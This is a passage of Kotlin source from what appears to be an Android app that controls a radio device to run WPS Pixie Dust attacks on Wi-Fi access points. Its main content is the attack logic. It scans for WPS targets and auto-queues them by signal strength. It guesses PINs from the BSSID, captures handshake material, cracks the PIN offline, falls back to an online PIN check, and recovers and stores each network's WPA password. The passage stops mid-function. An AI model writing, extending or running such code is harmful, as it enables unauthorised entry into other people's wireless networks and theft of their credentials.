package com.swp81x.nrsuite

import com.swp81x.nrsuite.core.credentials.CapturedCredential
import com.swp81x.nrsuite.core.credentials.CredentialSession
import com.swp81x.nrsuite.core.credentials.CredentialSource
import com.swp81x.nrsuite.core.credentials.CredentialStatus
import com.swp81x.nrsuite.core.log.LogLevel
import com.swp81x.nrsuite.core.wifi.NetworkTarget
import com.swp81x.nrsuite.core.wps.WpsPinAttemptResult
import com.swp81x.nrsuite.core.wps.WpsPinGenerator
import com.swp81x.nrsuite.core.wps.WpsPinRecord
import com.swp81x.nrsuite.core.wps.WpsPinSource
import com.swp81x.nrsuite.core.wps.WpsPixieAutoTarget
import com.swp81x.nrsuite.core.wps.WpsPixieAutoTargetStatus
import com.swp81x.nrsuite.core.wps.WPS_PIXIE_RECOMMENDED_RSSI_DBM
import com.swp81x.nrsuite.core.wps.buildWpsPixieAutoQueue
import com.swp81x.nrsuite.core.wps.WpsPixieAutoQueuePolicy
import com.swp81x.nrsuite.core.wps.isWpsPixieRssiRecommended
import com.swp81x.nrsuite.core.wps.shouldKeepWpsScanResults
import com.swp81x.nrsuite.core.wps.shouldRetryWpsTargetScan
import com.swp81x.nrsuite.core.wps.WpsPixieCapturedMaterial
import com.swp81x.nrsuite.core.wps.WpsPixieCracker
import com.swp81x.nrsuite.core.wps.WpsPixieMaterial
import java.util.UUID
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.launch
import kotlinx.coroutines.runInterruptible
import org.json.JSONObject

private const val WPS_PIXIE_M1_FALLBACK_TIMEOUT_MS = 15_000L
private const val WPS_PIXIE_PREPARE_FALLBACK_TIMEOUT_MS = 15_000L

data class WpsPixieLiveLogEntry(
    val time: String,
    val message: String,
)

data class WpsPixieLiveUiState(
    val scanning: Boolean = false,
    val targets: List<NetworkTarget> = emptyList(),
    val wpsOnly: Boolean = true,
    val selectedTarget: NetworkTarget? = null,
    val candidatePin: String = "",
    val candidateSource: WpsPinSource? = null,
    val running: Boolean = false,
    val runId: String? = null,
    val stage: String = "",
    val message: String = "",
    val material: WpsPixieCapturedMaterial? = null,
    val firstHalfValid: Boolean? = null,
    val recoveredPin: String? = null,
    val psk: String? = null,
    val error: String? = null,
    val locked: Boolean = false,
    val autoRetryUsed: Boolean = false,
    val lastAttemptCaptureOnly: Boolean = false,
    val retryCountdownSeconds: Int? = null,
    val autoPixieEnabled: Boolean = false,
    val autoPixieRunning: Boolean = false,
    val autoPixieTargets: List<WpsPixieAutoTarget> = emptyList(),
    val progressLog: List<WpsPixieLiveLogEntry> = emptyList(),
)

internal fun MainViewModel.logWpsPixieLive(message: String) {
    val time = java.time.LocalTime.now()
        .format(java.time.format.DateTimeFormatter.ofPattern("HH:mm:ss"))
    _wpsPixieLive.update { state ->
        if (state.progressLog.lastOrNull()?.message == message) {
            state
        } else {
            state.copy(
                progressLog = (state.progressLog + WpsPixieLiveLogEntry(time, message)).takeLast(250),
            )
        }
    }
}

internal fun MainViewModel.setWpsOnlyFilterImpl(enabled: Boolean) {
    if (_wpsPixieLive.value.running || _wpsPixieLive.value.autoPixieRunning) return
    _wpsPixieLive.update { it.copy(wpsOnly = enabled) }
}

internal fun MainViewModel.setAutoPixieEnabledImpl(enabled: Boolean) {
    val current = _wpsPixieLive.value
    if (current.running || current.autoPixieRunning) return
    if (current.autoPixieEnabled == enabled) return
    if (enabled) {
        // Enabling the mode is not a new run. Keep any completed queue results
        // on screen until the user starts a new queue or scans again.
        val queue = current.autoPixieTargets.ifEmpty {
            buildWpsPixieAutoQueue(current.targets)
        }
        val eligibleCount = queue.count { it.status == WpsPixieAutoTargetStatus.QUEUED }
        _wpsPixieLive.update {
            it.copy(
                autoPixieEnabled = true,
                autoPixieTargets = queue,
                message = when {
                    queue.isEmpty() -> "No actionable WPS targets in the current scan snapshot."
                    eligibleCount == 0 -> "Previous results retained. Scan again or run to rebuild the queue."
                    else -> "$eligibleCount target(s) queued from the current scan snapshot."
                },
            )
        }
        logWpsPixieLive("Auto Pixie enabled.")
    } else {
        // Do not clear queue/result state when toggling the mode off. This also
        // lets the user review recovered PIN/PSK values after a completed run.
        _wpsPixieLive.update { it.copy(autoPixieEnabled = false) }
        logWpsPixieLive("Auto Pixie disabled; results retained.")
    }
}

internal fun MainViewModel.startAutoPixieImpl(includeWeakTargets: Boolean = false) {
    if (deferStartUntilContinuousScanStopped("Auto Pixie") {
            startAutoPixieImpl(includeWeakTargets)
        }
    ) return
    val activeSession = session
    val current = _wpsPixieLive.value
    if (activeSession == null) {
        _wpsPixieLive.update { it.copy(error = "Connect to a device first.") }
        return
    }
    if (current.running || current.autoPixieRunning || current.scanning) return
    val queue = buildWpsPixieAutoQueue(
        targets = current.targets,
        policy = if (includeWeakTargets) {
            WpsPixieAutoQueuePolicy.INCLUDE_WEAK
        } else {
            WpsPixieAutoQueuePolicy.RECOMMENDED_ONLY
        },
    )
    val eligibleCount = queue.count { it.status == WpsPixieAutoTargetStatus.QUEUED }
    if (eligibleCount == 0) {
        val message = if (queue.isEmpty()) {
            "No actionable WPS targets in the current scan snapshot."
        } else {
            "No eligible WPS targets were selected. Use Try all to include weak targets."
        }
        _wpsPixieLive.update {
            it.copy(
                autoPixieEnabled = true,
                autoPixieTargets = queue,
                error = message,
                message = message,
                stage = "auto-empty",
            )
        }
        logWpsPixieLive("Auto Pixie not started: $message")
        return
    }
    wpsPixieAutoAdvanceJob?.cancel()
    wpsPixieAutoAdvanceJob = null
    _wpsPixieLive.update {
        it.copy(
            autoPixieEnabled = true,
            autoPixieRunning = true,
            autoPixieTargets = queue,
            running = false,
            runId = null,
            selectedTarget = null,
            candidatePin = "",
            candidateSource = null,
            material = null,
            firstHalfValid = null,
            recoveredPin = null,
            psk = null,
            error = null,
            locked = false,
            stage = "auto-queued",
            message = "Auto Pixie started with $eligibleCount eligible target(s).",
            autoRetryUsed = false,
            lastAttemptCaptureOnly = false,
            retryCountdownSeconds = null,
            progressLog = emptyList(),
        )
    }
    logWpsPixieLive(
        "Auto Pixie started using the current scan snapshot: $eligibleCount queued, " +
            "${queue.count { it.status == WpsPixieAutoTargetStatus.SKIPPED }} skipped below " +
            "the recommended $WPS_PIXIE_RECOMMENDED_RSSI_DBM dBm, " +
            "weak-target policy=$includeWeakTargets.",
    )
    appendLog(
        "WPS Pixie: Auto Pixie started with $eligibleCount target(s); " +
            "strongest RSSI first, one at a time.",
    )
    startNextAutoPixieTarget()
}

internal fun MainViewModel.scanWpsTargetsImpl() {
    scanWpsTargetsOnceImpl(preserveExisting = false)
}

internal fun MainViewModel.scanWpsTargetsOnceImpl(preserveExisting: Boolean) {
    val activeSession = session
    if (activeSession == null) {
        appendLog("WPS Pixie: connect to a device before scanning.", level = LogLevel.ERROR)
        return
    }
    if (_wpsPixieLive.value.scanning || _wpsPixieLive.value.running ||
        _wpsPixieLive.value.autoPixieRunning
    ) {
        return
    }
    if (!preserveExisting && !ensureRadioIdle("WPS Pixie Dust")) return
    wpsTargetScanJob?.cancel()
    wpsScanBatchSeen.clear()
    wifiScanDestination = WifiScanDestination.WPS
    _wpsPixieLive.update { state ->
        if (preserveExisting) {
            state.copy(scanning = true, error = null)
        } else {
            state.copy(
                scanning = true,
                targets = emptyList(),
                selectedTarget = null,
                autoPixieTargets = emptyList(),
                material = null,
                firstHalfValid = null,
                recoveredPin = null,
                psk = null,
                error = null,
                stage = "",
                progressLog = emptyList(),
            )
        }
    }
    if (!preserveExisting) {
        logWpsPixieLive("Scanning for WPS-enabled access points...")
    }
    wpsTargetScanJob = scope.launch {
        var scanOk = false
        try {
            val scan = runWpsLockScanWithRecovery(
                activeSession,
                destination = WifiScanDestination.WPS,
                includeNonWps = true,
            )
            val visibleTargetCount = _wpsPixieLive.value.targets.size
            val wpsTargetCount = _wpsPixieLive.value.targets.count { it.wps }
            val keepPartial = shouldKeepWpsScanResults(scan.receivedCount, visibleTargetCount)
            if (scan.response?.optBoolean("ok") == true) {
                scanOk = true
                if (shouldRetryWpsTargetScan(scan.reportedCount, scan.receivedCount)) {
                    appendLog(
                        "WPS Pixie: scan returned ${scan.reportedCount} target(s) but only " +
                            "${scan.receivedCount} complete result(s) arrived" +
                            (scan.transportError?.let { " ($it)" } ?: "") +
                            "; kept $visibleTargetCount partial target(s).",
                        level = LogLevel.ERROR,
                    )
                    logWpsPixieLive(
                        "Scan incomplete: ${scan.receivedCount} of ${scan.reportedCount} " +
                            "result(s) received; $wpsTargetCount WPS target(s) visible.",
                    )
                } else {
                    if (!preserveExisting) {
                        logWpsPixieLive(
                            "Scan complete: $wpsTargetCount WPS target(s) " +
                                "from $visibleTargetCount result(s).",
                        )
                        appendLog(
                            "WPS Pixie: WPS scan complete ($wpsTargetCount WPS target(s) " +
                                "from $visibleTargetCount result(s)).",
                        )
                    }
                }
            } else if (keepPartial) {
                appendLog(
                    "WPS Pixie: scan failed but kept $visibleTargetCount partial target(s).",
                    level = LogLevel.ERROR,
                )
                logWpsPixieLive("Scan failed; kept $visibleTargetCount partial target(s).")
            } else {
                val message = scan.response?.optString("error")?.takeIf { it.isNotBlank() }
                    ?: scan.response?.optString("msg")?.takeIf { it.isNotBlank() }
                    ?: "scan timed out"
                _wpsPixieLive.update { it.copy(error = message) }
                logWpsPixieLive("Scan failed: $message")
                appendLog("WPS Pixie: WPS scan failed: $message", level = LogLevel.ERROR)
            }
        } finally {
            if (wifiScanDestination == WifiScanDestination.WPS) {
                wifiScanDestination = null
            }
            val seen = wpsScanBatchSeen.toSet()
            _wpsPixieLive.update { state ->
                val filtered = if (preserveExisting && scanOk) {
                    state.targets.filter { it.bssid.uppercase() in seen && it.rssi >= -95 }
                } else {
                    state.targets
                }
                val selected = state.selectedTarget?.let { current ->
                    filtered.firstOrNull { it.bssid.equals(current.bssid, ignoreCase = true) }
                }
                state.copy(
                    scanning = false,
                    targets = filtered,
                    selectedTarget = selected,
                )
            }
            wpsTargetScanJob = null
        }
    }
}

internal fun MainViewModel.observeWpsScanTargetImpl(target: NetworkTarget) {
    // Keep every scanned AP in the live module so the WPS-only toggle can be
    // switched off. Open/none security is explicitly treated as non-WPS even
    // if a surprising scan result sets the WPS flag.
    val openNetwork = target.security.equals("OPEN", ignoreCase = true) ||
        target.security.equals("NONE", ignoreCase = true)
    val normalized = target.copy(wps = target.wps && !openNetwork)
    val previous = _wpsPixieLive.value.targets.firstOrNull {
        it.bssid.equals(normalized.bssid, ignoreCase = true)
    }
    wpsScanBatchSeen.add(normalized.bssid.uppercase())
    _wpsPixieLive.update { state ->
        state.copy(
            targets = (state.targets.filterNot {
                it.bssid.equals(normalized.bssid, ignoreCase = true)
            } + normalized).sortedByDescending { it.rssi },
        )
    }
    if (normalized.wps && previous?.wps != true) {
        logWpsPixieLive(
            "WPS target: ${normalized.ssid.ifBlank { "(hidden)" }} (${normalized.bssid})",
        )
    }
}

internal fun MainViewModel.observeWpsLockScanTargetImpl(ap: com.swp81x.nrsuite.core.wps.WpsLockAccessPoint) {
    wpsScanBatchSeen.add(ap.bssid.uppercase())
    val target = NetworkTarget(
        ssid = ap.ssid,
        bssid = ap.bssid,
        channel = ap.channel,
        rssi = ap.rssi,
        security = ap.security,
        wps = true,
        vendor = ap.vendor,
        ouiWhitelisted = ap.ouiWhitelisted,
        ouiBlacklisted = ap.ouiBlacklisted,
        wpsLockState = ap.lockState,
    )
    val previous = _wpsPixieLive.value.targets.firstOrNull {
        it.bssid.equals(ap.bssid, ignoreCase = true)
    }
    _wpsPixieLive.update { state ->
        state.copy(
            targets = (state.targets.filterNot {
                it.bssid.equals(ap.bssid, ignoreCase = true)
            } + target).sortedByDescending { it.rssi },
        )
    }
    if (previous == null || previous.wpsLockState != target.wpsLockState) {
        logWpsPixieLive(
            "WPS target: ${ap.ssid.ifBlank { "(hidden)" }} (${ap.bssid}) · ${ap.lockState.name.lowercase().replace('_', ' ')}",
        )
    }
}

internal fun MainViewModel.selectWpsTargetImpl(target: NetworkTarget) {
    if (_wpsPixieLive.value.running || _wpsPixieLive.value.autoPixieRunning) return
    if (!target.wps) {
        logWpsPixieLive("Ignoring non-WPS target ${target.bssid}.")
        return
    }
    val resolved = resolveWpsPixieCandidate(target)
    val stored = resolved.stored
    val generated = resolved.generated
    val candidatePin = resolved.pin
    val source = resolved.source
    _wpsPixieLive.update {
        it.copy(
            selectedTarget = target,
            candidatePin = candidatePin,
            candidateSource = source,
            autoPixieTargets = emptyList(),
            material = null,
            firstHalfValid = null,
            recoveredPin = null,
            psk = null,
            error = null,
            locked = false,
            stage = "",
            message = if (stored != null) "Loaded stored PIN for this BSSID." else {
                if (generated != null) "Generated likely PIN from BSSID OUI." else "Using fallback PIN 12345670."
            },
            autoRetryUsed = false,
            lastAttemptCaptureOnly = false,
            progressLog = emptyList(),
        )
    }
    logWpsPixieLive("Selected ${target.ssid.ifBlank { "(hidden)" }}.")
    logWpsPixieLive("Candidate PIN $candidatePin from ${source.name.lowercase()}.")
}

internal fun MainViewModel.setWpsCandidatePinImpl(value: String) {
    if (_wpsPixieLive.value.running || _wpsPixieLive.value.autoPixieRunning) return
    val normalized = value.filter { it.isDigit() }.take(8)
    _wpsPixieLive.update { state ->
        state.copy(
            candidatePin = normalized,
            candidateSource = WpsPinSource.MANUAL,
            material = null,
            firstHalfValid = null,
            recoveredPin = null,
            psk = null,
            error = null,
            locked = false,
            stage = "",
            message = if (normalized.length == 4 || normalized.length == 8) {
                "Manual PIN ready for full M4-M8 validation."
            } else {
                "Enter a 4- or 8-digit WPS PIN."
            },
            autoRetryUsed = false,
            retryCountdownSeconds = null,
        )
    }
    logWpsPixieLive("Candidate PIN changed to ${normalized.ifBlank { "(empty)" }} (manual).")
}

internal fun MainViewModel.useGeneratedWpsPinImpl() {
    if (_wpsPixieLive.value.running || _wpsPixieLive.value.autoPixieRunning) return
    val target = _wpsPixieLive.value.selectedTarget ?: return
    val generated = WpsPinGenerator.getLikely(target.bssid)
    val pin = generated ?: "12345670"
    _wpsPixieLive.update { state ->
        state.copy(
            candidatePin = pin,
            candidateSource = WpsPinSource.GENERATED,
            material = null,
            firstHalfValid = null,
            recoveredPin = null,
            psk = null,
            error = null,
            locked = false,
            stage = "",
            message = if (generated != null) {
                "Generated likely PIN restored."
            } else {
                "Fallback PIN 12345670 restored."
            },
            autoRetryUsed = false,
            retryCountdownSeconds = null,
        )
    }
    logWpsPixieLive("Candidate PIN reset to generated value $pin.")
}

internal fun MainViewModel.startWpsPixieLiveAttemptImpl(
    pinOverride: String? = null,
    sourceOverride: WpsPinSource? = null,
    reuseMac: Boolean = false,
) {
    if (deferStartUntilContinuousScanStopped("WPS Pixie Dust") {
            startWpsPixieLiveAttemptImpl(pinOverride, sourceOverride, reuseMac)
        }
    ) return
    val activeSession = session
    val state = _wpsPixieLive.value
    val target = state.selectedTarget
    if (activeSession == null) {
        val message = "Connect to a device first."
        _wpsPixieLive.update { it.copy(running = false, error = message, stage = "error") }
        failCurrentAutoPixieTarget(message)
        return
    }
    if (target == null) {
        val message = "Select a WPS target first."
        _wpsPixieLive.update { it.copy(running = false, error = message, stage = "error") }
        failCurrentAutoPixieTarget(message)
        return
    }
    if (state.running) return
    if (!isWpsPixieRssiRecommended(target.rssi)) {
        logWpsPixieLive(
            "Warning: target RSSI ${target.rssi} dBm is below the recommended " +
                "$WPS_PIXIE_RECOMMENDED_RSSI_DBM dBm.",
        )
    }
    val pin = pinOverride ?: state.candidatePin
    val source = sourceOverride ?: state.candidateSource ?: WpsPinSource.MANUAL
    val automaticRetry = pinOverride != null
    // Generated/fallback PINs are unverified guesses. Capture M3 only and let
    // the offline search decide the PIN instead of consuming a wrong-PIN M4
    // validation. Stored/manual/recovered PINs still use the full M4-M8 path.
    val captureOnly = !automaticRetry && source == WpsPinSource.GENERATED
    if (pin.length != 8 && pin.length != 4) {
        val message = "PIN must be 4 or 8 digits."
        _wpsPixieLive.update { it.copy(running = false, error = message, stage = "error") }
        failCurrentAutoPixieTarget(message)
        return
    }
    val runId = UUID.randomUUID().toString()
    wpsPixiePrepareWatchdogJob?.cancel()
    wpsPixiePrepareWatchdogJob = null
    wpsPixieM1WatchdogJob?.cancel()
    wpsPixieM1WatchdogJob = null
    logWpsPixieLive("Starting WPS attempt with PIN $pin (${source.name.lowercase()}).")
    _wpsPixieLive.update {
        it.copy(
            running = true,
            runId = runId,
            candidatePin = pin,
            candidateSource = source,
            stage = "starting",
            message = "Sending WPS attempt to firmware...",
            error = null,
            locked = false,
            psk = null,
            material = if (automaticRetry) it.material else null,
            firstHalfValid = null,
            recoveredPin = if (automaticRetry) it.recoveredPin else null,
            autoRetryUsed = if (automaticRetry) it.autoRetryUsed else false,
            lastAttemptCaptureOnly = captureOnly,
            retryCountdownSeconds = null,
        )
    }
    scope.launch {
        val args = JSONObject().apply {
            put("bssid", target.bssid)
            put("ssid", target.ssid)
            put("channel", target.channel)
            put("band", if (target.channel <= 14) "2g" else "5g")
            put("pin", pin)
            put("pin_source", source.name.lowercase())
            put("capture_only", captureOnly)
            put("reuse_mac", reuseMac)
            put("run_id", runId)
        }
        val response = runCatching {
            activeSession.sendCommand("WPS_PIXIE_ATTEMPT", args, timeoutMs = 12_000)
        }.getOrNull()
        if (response?.optBoolean("ok") != true) {
            val code = response?.optString("error").orEmpty().ifBlank {
                response?.optString("msg").orEmpty()
            }
            val memoryDetail = buildString {
                if (response?.has("free_heap") == true) {
                    append(" free_heap=${response.optInt("free_heap")}")
                }
                if (response?.has("largest_block") == true) {
                    append(" largest_block=${response.optInt("largest_block")}")
                }
            }.trim()
            val message = when (code) {
                "softap_start_failed" -> "Firmware could not start the hidden WPS helper SoftAP."
                "apsta_failed" -> "Firmware could not enable Wi-Fi AP+STA mode."
                "set_channel_failed" -> "Firmware could not tune to the target channel."
                "wps_pixie_not_supported" -> "This firmware build does not support WPS Pixie Dust."
                "wps_pixie_busy" -> "A WPS Pixie attempt is already running."
                "wps_pixie_queue_failed" -> "Firmware could not allocate the WPS receive queue."
                "" -> "No command response from firmware."
                else -> code
            } + if (memoryDetail.isBlank()) "" else " [$memoryDetail]"
            _wpsPixieLive.update { it.copy(running = false, error = message, stage = "error") }
            appendLog("WPS Pixie attempt failed to start: $message", level = LogLevel.ERROR)
            failCurrentAutoPixieTarget(message)
        }
    }
}

internal fun MainViewModel.stopWpsPixieLiveAttemptImpl() {
    val activeSession = session
    val current = _wpsPixieLive.value
    val runId = current.runId
    val stoppingAutoQueue = current.autoPixieRunning
    wpsPixiePrepareWatchdogJob?.cancel()
    wpsPixiePrepareWatchdogJob = null
    wpsPixieM1WatchdogJob?.cancel()
    wpsPixieM1WatchdogJob = null
    wpsPixieAutoAdvanceJob?.cancel()
    wpsPixieAutoAdvanceJob = null
    wpsPixieAutoTerminalFallbackJob?.cancel()
    wpsPixieAutoTerminalFallbackJob = null
    wpsPixieAutoTargetWatchdogJob?.cancel()
    wpsPixieAutoTargetWatchdogJob = null
    wpsPixieLiveJob?.cancel()
    wpsPixieLiveJob = null
    _wpsPixieLive.update { state ->
        val autoTargets = if (stoppingAutoQueue) {
            state.autoPixieTargets.map { target ->
                when (target.status) {
                    WpsPixieAutoTargetStatus.RUNNING,
                    WpsPixieAutoTargetStatus.PIN_RECOVERED,
                    WpsPixieAutoTargetStatus.QUEUED -> target.copy(
                        status = WpsPixieAutoTargetStatus.SKIPPED,
                        message = "Stopped by user",
                    )

                    else -> target
                }
            }
        } else {
            state.autoPixieTargets
        }
        state.copy(
            running = false,
            autoPixieRunning = false,
            autoPixieTargets = autoTargets,
            stage = if (stoppingAutoQueue) "auto-complete" else "stopped",
            message = if (stoppingAutoQueue) {
                "Auto Pixie stopped by user."
            } else {
                "Stopping WPS attempt..."
            },
            retryCountdownSeconds = null,
            error = null,
        )
    }
    scope.launch {
        if (activeSession != null) {
            runCatching {
                activeSession.sendCommand(
                    "WPS_PIXIE_STOP",
                    JSONObject().put("run_id", runId.orEmpty()),
                    timeoutMs = 5_000,
                )
            }
        }
        resumeContinuousScanAfterModuleImpl()
    }
}

/** Called from MainViewModel's central bridge event collector. */
internal fun MainViewModel.handleWpsPixieLiveEventImpl(event: JSONObject) {
    val stateRunId = _wpsPixieLive.value.runId
    val eventRunId = event.optString("run_id")
    if (stateRunId != null && eventRunId.isNotBlank() && eventRunId != stateRunId) {
        return
    }
    when (event.optString("type")) {
        "wps_pixie_progress" -> {
            val stage = event.optString("stage")
            val message = event.optString("message")
            val terminalStage = stage == "complete" || stage == "stopped"
            _wpsPixieLive.update {
                it.copy(
                    // Progress events update presentation only. The operation
                    // lifecycle handlers below are the single owner of `running`.
                    running = if (terminalStage) false else it.running,
                    stage = stage,
                    message = message,
                )
            }
            if (stage == "prepare") {
                armWpsPixiePrepareWatchdog(_wpsPixieLive.value.runId)
            } else {
                wpsPixiePrepareWatchdogJob?.cancel()
                wpsPixiePrepareWatchdogJob = null
            }
            if (stage == "identity" && message.contains("Associated", ignoreCase = true)) {
                armWpsPixieM1Watchdog(_wpsPixieLive.value.runId)
            } else if (stage in setOf(
                    "m1", "m2", "m3", "m4", "m5", "m6", "m7", "m8",
                    "wrong-pin", "complete", "stopped",
                )
            ) {
                wpsPixieM1WatchdogJob?.cancel()
                wpsPixieM1WatchdogJob = null
            }
            logWpsPixieLive(
                if (message.isBlank()) stage else "$stage: $message",
            )
            updateCurrentAutoPixieTarget(
                message = if (message.isBlank()) stage else "$stage: $message",
            )
            if (terminalStage && stage == "complete") {
                scheduleAutoPixieTerminalFallback()
            }
        }

        "wps_pixie_wrong_pin" -> {
            wpsPixieAutoTerminalFallbackJob?.cancel()
            wpsPixieAutoTerminalFallbackJob = null
            wpsPixiePrepareWatchdogJob?.cancel()
            wpsPixiePrepareWatchdogJob = null
            wpsPixieM1WatchdogJob?.cancel()
            wpsPixieM1WatchdogJob = null
            val material = parseWpsPixieMaterialEvent(event)
            val m3Only = event.optBoolean("m3_only", false)
            val message = if (m3Only) {
                "M3 captured; starting offline Pixie Dust crack."
            } else {
                "PIN rejected; starting offline Pixie Dust crack."
            }
            _wpsPixieLive.update {
                it.copy(
                    material = material,
                    firstHalfValid = if (event.has("first_half_valid")) {
                        event.optBoolean("first_half_valid")
                    } else {
                        null
                    },
                    stage = if (m3Only) "m3-captured" else "wrong-pin",
                    message = message,
                    lastAttemptCaptureOnly = m3Only,
                )
            }
            updateCurrentAutoPixieTarget(message = message)
            logWpsPixieLive(
                (if (m3Only) "M3 material captured." else "PIN rejected.") +
                    if (event.has("first_half_valid")) {
                        " First half ${if (event.optBoolean("first_half_valid")) "valid" else "not confirmed"}."
                    } else {
                        ""
                    },
            )
            if (material == null) {
                val failure = "Firmware did not provide complete M1/M2/M3 material."
                _wpsPixieLive.update {
                    it.copy(
                        running = false,
                        error = failure,
                    )
                }
                failCurrentAutoPixieTarget(failure)
                resumeContinuousScanAfterModuleImpl()
                return
            }
            startAutomaticWpsPixieCrack(material)
        }

        "wps_pixie_psk" -> {
            wpsPixieAutoTerminalFallbackJob?.cancel()
            wpsPixieAutoTerminalFallbackJob = null
            wpsPixiePrepareWatchdogJob?.cancel()
            wpsPixiePrepareWatchdogJob = null
            wpsPixieM1WatchdogJob?.cancel()
            wpsPixieM1WatchdogJob = null
            val psk = event.optString("psk")
            val pin = event.optString("pin").ifBlank { _wpsPixieLive.value.candidatePin }
            val target = _wpsPixieLive.value.selectedTarget
            _wpsPixieLive.update {
                it.copy(
                    running = false,
                    stage = "complete",
                    message = "WPS PSK recovered.",
                    psk = psk,
                    recoveredPin = pin,
                    retryCountdownSeconds = null,
                    error = null,
                )
            }
            if (target != null && psk.isNotBlank()) {
                logWpsPixieLive("PSK recovered and saved for ${target.ssid}.")
                saveWpsPixieSuccessImpl(target, pin, psk)
                completeAutoPixieWithPsk(pin, psk)
            } else if (_wpsPixieLive.value.autoPixieRunning) {
                failCurrentAutoPixieTarget(
                    "Firmware reported completion without a usable password.",
                )
            }
        }

        "wps_pixie_error" -> {
            wpsPixieAutoTerminalFallbackJob?.cancel()
            wpsPixieAutoTerminalFallbackJob = null
            wpsPixiePrepareWatchdogJob?.cancel()
            wpsPixiePrepareWatchdogJob = null
            wpsPixieM1WatchdogJob?.cancel()
            wpsPixieM1WatchdogJob = null
            val code = event.optString("code")
            val stopped = code == "stopped"
            val locked = code == "wps_locked" || code == "m2d" || code == "nack_before_m3"
            val message = event.optString("message").ifBlank {
                if (locked) "AP may be WPS locked. Wait before retrying." else "WPS attempt failed."
            }
            val current = _wpsPixieLive.value
            if (stopped && !current.running && !current.autoPixieRunning) {
                return
            }
            _wpsPixieLive.update {
                it.copy(
                    running = false,
                    stage = if (stopped) "stopped" else "error",
                    message = message,
                    error = if (stopped) null else message,
                    locked = locked,
                    retryCountdownSeconds = null,
                )
            }
            if (!stopped) {
                val rxDiagnostics = buildList {
                    fun addInt(key: String, label: String? = null) {
                        if (event.has(key)) {
                            add("${label ?: key}=${event.optInt(key)}")
                        }
                    }
                    addInt("rx_eapol_seen", "eapol_seen")
                    addInt("rx_eapol_queued", "eapol_queued")
                    addInt("rx_eapol_dropped", "eapol_dropped")
                    addInt("rx_eapol_parsed", "eapol_parsed")
                    addInt("rx_m1", "m1")
                    addInt("rx_m3", "m3")
                    addInt("rx_m5", "m5")
                    addInt("rx_m7", "m7")
                    addInt("m3_retries", "m3_retries")
                    addInt("last_rx_eap_id", "last_eap_id")
                    addInt("last_rx_wps_message", "last_wps_msg")
                    addInt("last_rx_eapol_len", "last_eapol_len")
                    addInt("rx_eapol_unparsed", "eapol_unparsed")
                    addInt("last_unparsed_eap_code", "unparsed_eap_code")
                    addInt("last_unparsed_eap_type", "unparsed_eap_type")
                    addInt("m2_tx_count", "m2_tx")
                    addInt("last_m2_len", "m2_len")
                    addInt("last_m2_eap_id", "m2_eap_id")
                    event.optString("station_mac").takeIf { it.isNotBlank() }?.let {
                        add("station_mac=$it")
                    }
                }.joinToString(", ")
                logWpsPixieLive("ERROR: $message")
                if (rxDiagnostics.isNotBlank()) {
                    logWpsPixieLive("WPS RX diagnostics: $rxDiagnostics")
                }
                appendLog(
                    "WPS Pixie: $message" + if (rxDiagnostics.isBlank()) "" else " [$rxDiagnostics]",
                    level = LogLevel.ERROR,
                )
                failCurrentAutoPixieTarget(message)
            } else {
                logWpsPixieLive(message)
                failCurrentAutoPixieTarget(message)
            }
        }
    }
}

private fun MainViewModel.startAutomaticWpsPixieCrack(material: WpsPixieCapturedMaterial) {
    val target = _wpsPixieLive.value.selectedTarget ?: return
    val state = _wpsPixieLive.value
    if (state.autoRetryUsed) {
        val message = "Recovered PIN also failed. Stop and check for WPS lockout."
        _wpsPixieLive.update {
            it.copy(
                running = false,
                error = message,
            )
        }
        failCurrentAutoPixieTarget(message)
        return
    }
    wpsPixiePrepareWatchdogJob?.cancel()
    wpsPixiePrepareWatchdogJob = null
    wpsPixieM1WatchdogJob?.cancel()
    wpsPixieM1WatchdogJob = null
    logWpsPixieLive("Starting offline Pixie Dust PIN search.")
    appendLog("WPS Pixie: starting offline PIN search.")
    _wpsPixieLive.update { it.copy(running = true, autoRetryUsed = true, stage = "cracking") }
    wpsPixieLiveJob?.cancel()
    wpsPixieLiveJob = scope.launch(Dispatchers.Default) {
        try {
            var lastLoggedPhase: WpsPixieCracker.Progress.Phase? = null
            val recovered = runInterruptible {
                WpsPixieCracker.crack(
                    material = mainThreadMaterialWithAuthKey(material),
                    shouldStop = { Thread.currentThread().isInterrupted },
                    onProgress = { progress ->
                        if (lastLoggedPhase != progress.phase) {
                            lastLoggedPhase = progress.phase
                            logWpsPixieLive("Offline crack: ${progress.phase.label}.")
                        }
                        _wpsPixieLive.update {
                            it.copy(
                                message = "${progress.phase.label}: ${progress.tested}/${progress.total}",
                            )
                        }
                    },
                )
            }
            if (recovered == null) {
                val fallbackPin = state.candidatePin.trim()
                val canTryCandidateOnline =
                    state.lastAttemptCaptureOnly &&
                        (fallbackPin.length == 4 || fallbackPin.length == 8)

                if (!canTryCandidateOnline) {
                    val message =
                        "Offline Pixie Dust crack found no PIN. AP may be locked or material is invalid."
                    appendLog("WPS Pixie: offline PIN search found no match.", level = LogLevel.ERROR)
                    _wpsPixieLive.update {
                        it.copy(running = false, error = message)
                    }
                    failCurrentAutoPixieTarget(message)
                    return@launch
                }

                // The AP is not Pixie-vulnerable, but the candidate PIN may
                // still be correct. The firmware still holds the M3 session;
                // validate the original candidate online before giving up.
                logWpsPixieLive(
                    "Offline search found no PIN; trying candidate PIN $fallbackPin online.",
                )
                appendLog(
                    "WPS Pixie: offline search found no PIN; continuing the active session with candidate PIN $fallbackPin.",
                )
                _wpsPixieLive.update {
                    it.copy(
                        running = true,
                        stage = "continuing",
                        message = "No offline PIN match; verifying the candidate PIN online...",
                        retryCountdownSeconds = null,
                        error = null,
                    )
                }
                val activeSession = session
                val runId = _wpsPixieLive.value.runId
                if (activeSession == null || runId.isNullOrBlank()) {
                    val message = "WPS session is no longer available."
                    _wpsPixieLive.update {
                        it.copy(running = false, error = message)
                    }
                    failCurrentAutoPixieTarget(message)
                    return@launch
                }
                val response = runCatching {
                    activeSession.sendCommand(
                        "WPS_PIXIE_CONTINUE",
                        JSONObject().apply {
                            put("run_id", runId)
                            put("pin", fallbackPin)
                            put(
                                "pin_source",
                                state.candidateSource?.name?.lowercase() ?: "generated",
                            )
                        },
                        timeoutMs = 5_000,
                    )
                }.getOrNull()
                if (response?.optBoolean("ok") != true) {
                    val code = response?.optString("error").orEmpty().ifBlank {
                        response?.optString("msg").orEmpty()
                    }
                    val message = code.ifBlank {
                        "Firmware could not validate the candidate PIN online."
                    }
                    _wpsPixieLive.update {
                        it.copy(running = false, stage = "error", error = message)
                    }
